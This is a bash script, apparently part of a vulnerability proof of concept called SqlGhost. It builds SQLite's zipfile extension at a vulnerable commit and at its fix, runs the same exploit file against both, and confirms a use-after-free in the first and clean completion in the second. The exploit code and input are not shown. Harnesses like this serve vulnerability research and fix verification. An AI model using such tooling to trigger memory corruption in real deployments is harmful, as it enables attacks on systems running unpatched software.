#!/usr/bin/env bash
# SqlGhost — build the vulnerable and fixed zipfile extension against the real
# SQLite core, then run the identical exploit against both.
set -u
cd "$(dirname "$0")"
here=$PWD
build=$here/.build
mkdir -p "$build/v" "$build/f"

zig=${ZIG:-}
if [ -z "$zig" ]; then
  if command -v zig >/dev/null 2>&1; then
    zig=$(command -v zig)
  elif [ -x /home/millie/tools/toolchain/zig-linux-x86_64-0.14.0/zig ]; then
    zig=/home/millie/tools/toolchain/zig-linux-x86_64-0.14.0/zig
  else
    echo "SqlGhost: need a C compiler (zig cc)" >&2; exit 1
  fi
fi

zso=$(ls -1 /usr/lib/*/libz.so.1 /lib/*/libz.so.1 2>/dev/null | head -1)
[ -n "$zso" ] || { echo "SqlGhost: libz.so.1 not found" >&2; exit 1; }

cflags="-O0 -DSQLITE_CORE -DSQLITE_THREADSAFE=0 -DSQLITE_OMIT_LOAD_EXTENSION -DSQLITE_OMIT_LOOKASIDE -I$here"

if [ ! -f "$build/sqlite3.c" ]; then
  gzip -dc "$here/sqlite3.c.gz" > "$build/sqlite3.c" || exit 1
fi
if [ ! -f "$build/sqlite3.o" ]; then
  "$zig" cc $cflags -c "$build/sqlite3.c" -o "$build/sqlite3.o" || exit 1
fi

"$zig" cc $cflags -DVULN  "$here/driver.c" "$here/zipfile_vuln.c"  "$here/eval_ext.c" \
    "$build/sqlite3.o" "$zso" -o "$build/sqlghost_vuln" -lm || exit 1
"$zig" cc $cflags -DFIXED "$here/driver.c" "$here/zipfile_fixed.c" "$here/eval_ext.c" \
    "$build/sqlite3.o" "$zso" -o "$build/sqlghost_fixed" -lm || exit 1

echo "== vulnerable: ext/misc/zipfile.c @ 3c3247d (parent of fix 0efadf7) =="
( cd "$build/v" && "$build/sqlghost_vuln" poc.zip > out.txt 2>&1 )
vrc=$?
cat "$build/v/out.txt"
[ $vrc -eq 0 ] || { echo "FAIL: vulnerable run exited $vrc" >&2; exit 1; }
grep -q "SQLGHOST_MARKER" "$build/v/out.txt" || { echo "FAIL: no UAF marker" >&2; exit 1; }

echo
echo "== fixed: ext/misc/zipfile.c @ 0efadf7 (while-loop fix) =="
( cd "$build/f" && "$build/sqlghost_fixed" poc.zip > out.txt 2>&1 )
frc=$?
cat "$build/f/out.txt"
[ $frc -eq 0 ] || { echo "FAIL: fixed run exited $frc" >&2; exit 1; }
grep -q "FIXED_BUILD_NO_UAF" "$build/f/out.txt" || { echo "FAIL: fixed build did not reach SQLITE_DONE" >&2; exit 1; }
if grep -q "SQLGHOST_MARKER" "$build/f/out.txt"; then
  echo "FAIL: fixed build also faulted" >&2; exit 1
fi

echo
echo "SqlGhost: differential confirmed (vulnerable UAF fault, fixed SQLITE_DONE)."
exit 0
